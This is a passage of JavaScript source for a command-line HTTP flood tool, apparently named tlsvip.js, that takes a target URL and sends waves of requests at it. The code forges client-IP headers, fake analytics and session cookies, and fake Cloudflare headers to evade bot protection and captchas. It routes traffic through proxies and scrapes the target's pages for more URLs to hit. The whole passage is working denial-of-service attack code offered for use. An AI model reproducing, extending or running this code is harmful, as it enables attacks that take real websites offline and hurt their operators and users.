          `visid_incap_${Math.floor(Math.random() * 1000)}_${crypto.randomBytes(16).toString("hex")}=${crypto.randomBytes(32).toString("hex")}`;
        break;
    }

    const baseCookies =
      `_ga=GA1.2.${Math.floor(Math.random() * 1000000000)}.${timestamp}; ` +
      `_gid=GA1.2.${Math.floor(Math.random() * 1000000000)}.${timestamp}; ` +
      `_gat=1; ` +
      `sessionid=${crypto.randomBytes(16).toString("hex")}; ` +
      `csrftoken=${crypto.randomBytes(32).toString("hex")}`;

    const cookies = additionalCookies
      ? `${baseCookies}; ${additionalCookies}`
      : baseCookies;

    const headers = [
      `GET ${parsed.path || "/"} HTTP/1.1`,
      `Host: ${parsed.hostname}`,
      `User-Agent: ${flooder.randomUA()}`,
      `Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8`,
      `Accept-Language: en-US,en;q=0.9`,
      `Accept-Encoding: identity`,
      `Connection: keep-alive`,
      `Upgrade-Insecure-Requests: 1`,
      `Cache-Control: max-age=0`,
      `X-Forwarded-For: ${ipHeaders["X-Forwarded-For"]}`,
      `X-Real-IP: ${ipHeaders["X-Real-IP"]}`,
      `X-Client-IP: ${ipHeaders["X-Client-IP"]}`,
      `X-Cluster-Client-IP: ${ipHeaders["X-Cluster-Client-IP"]}`,
      `CF-Connecting-IP: ${ipHeaders["CF-Connecting-IP"]}`,
      `True-Client-IP: ${ipHeaders["True-Client-IP"]}`,
      `X-Originating-IP: ${ipHeaders["X-Originating-IP"]}`,
      `X-Remote-IP: ${ipHeaders["X-Remote-IP"]}`,
      `X-Remote-Addr: ${ipHeaders["X-Remote-Addr"]}`,
      `Forwarded: ${ipHeaders["Forwarded"]}`,
      `Referer: https://www.google.com/`,
      `Sec-Fetch-Dest: document`,
      `Sec-Fetch-Mode: navigate`,
      `Sec-Fetch-Site: cross-site`,
      `Sec-Fetch-User: ?1`,
      `TE: trailers`,
      `Cookie: ${cookies}`,
      `X-Client-Data: ${crypto.randomBytes(8).toString("hex")}`,
      `X-Request-ID: ${crypto.randomBytes(16).toString("hex")}`,
      `X-Visit-Token: ${visitToken}`,
      `X-Fingerprint: ${fingerprint}`,
      `CF-IPCountry: US`,
      `CF-Ray: ${crypto.randomBytes(8).toString("hex")}`,
      `CF-Visitor: {"scheme":"https"}`,
      captchaHeaders,
      `\r\n`,
    ].join("\r\n");

    return new Promise((resolve) => {
      tlsSocket.write(headers);

      tlsSocket.on("data", (data) => {
        const response = data.toString();
        if (
          response.includes("HTTP/1.1 200") ||
          response.includes("HTTP/1.1 301") ||
          response.includes("HTTP/1.1 302") ||
          response.includes("HTTP/2 200")
        ) {
          successfulRequests++;

          if (response.includes("text/html")) {
            const urlRegex = /https?:\/\/[^"'\\s>]+/g;
            const matches = response.match(urlRegex) || [];
            matches.forEach((u) => {
              if (!foundUrls.includes(u)) {
                foundUrls.push(u);
              }
            });
          }
        } else {
          failedRequests++;
        }

        resolve(1);
        tlsSocket.end();
      });

      tlsSocket.on("error", () => {
        failedRequests++;
        resolve(0);
      });

      tlsSocket.setTimeout(500, () => {
        tlsSocket.destroy();
        failedRequests++;
        resolve(0);
      });
    });
  } catch (error) {
    failedRequests++;
    return 0;
  }
}

async function launchAttack(target) {
  const parsed = url.parse(target);
  const captchaType = await flooder.detectCaptchaType(parsed);

  if (captchaType) {
    return sendBypassedRequest(parsed, captchaType);
  }

  return sendBypassedRequest(parsed, null);
}

async function launchSecondWave(targets) {
  const attackPromises = [];
  targets.forEach((target) => {
    for (let i = 0; i < SECOND_WAVE_ATTACKS; i++) {
      attackPromises.push(launchAttack(target));
    }
  });
  await Promise.all(attackPromises);
}

async function floodTarget(targetUrl) {
  console.log(`\x1b[1m\x1b[36m🔥 Starting Attack\x1b[0m`);

  await loadProxies();

  const parsed = url.parse(targetUrl);

  try {
    const response = await new Promise((resolve) => {
      const req = https.get(
        {
          hostname: parsed.hostname,
          port: parsed.port || 443,
          path: parsed.path || "/",
          timeout: 15000,
          headers: {
            "User-Agent": USER_AGENTS[0],
            Accept:
              "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          },
          rejectUnauthorized: false,
        },
        (res) => {
          let data = "";
          res.on("data", (chunk) => (data += chunk));
          res.on("end", () => resolve({ data, headers: res.headers }));
        },
      );

      req.on("error", () => resolve({ data: null, headers: {} }));
      req.on("timeout", () => {
        req.destroy();
        resolve({ data: null, headers: {} });
      });
    });

    if (response.data) {
      const urlRegex = /https?:\/\/[^"'\\s>]+/g;
      const matches = response.data.match(urlRegex) || [];
      foundUrls = [...matches, targetUrl];
    } else {
      foundUrls = [targetUrl];
    }
  } catch (e) {
    foundUrls = [targetUrl];
  }

  console.log(`🔥 Found ${foundUrls.length} URLs to attack`);

  const startTime = Date.now();
  let waveCount = 0;

  const statsInterval = setInterval(() => {
    showStats();
  }, 3000);

  for (let repeat = 0; repeat < MAX_REPEATS && STATE.running; repeat++) {
    waveCount++;
    await launchSecondWave(foundUrls);
    if (waveCount % 50 === 0) {
      console.log(`🔥 Wave ${waveCount} completed`);
    }
    await new Promise((r) => setTimeout(r, ATTACK_DELAY));
  }

  clearInterval(statsInterval);

  const duration = Math.floor((Date.now() - startTime) / 1000);
  console.log(
    `\x1b[1m\x1b[31m🔥 Attack Stopped - Duration: ${duration}s | Total Requests: ${requestCounter}\x1b[0m`,
  );
}

const targetUrl = process.argv[2];
if (!targetUrl) {
  console.log("🔥 Usage: node tlsvip.js <target_url>");
  process.exit(1);
}
if (!/^https?:\/\//i.test(targetUrl)) {
  console.error("🔥 Error: URL must start with http:// or https://");
  process.exit(1);
}

floodTarget(targetUrl).catch(console.error);

process.on("SIGINT", () => {
  STATE.running = false;
  setTimeout(() => {
    console.log(`\x1b[1m\x1b[31m🔥 Attack Stopped by user\x1b[0m`);
    process.exit();
  }, 100);
});
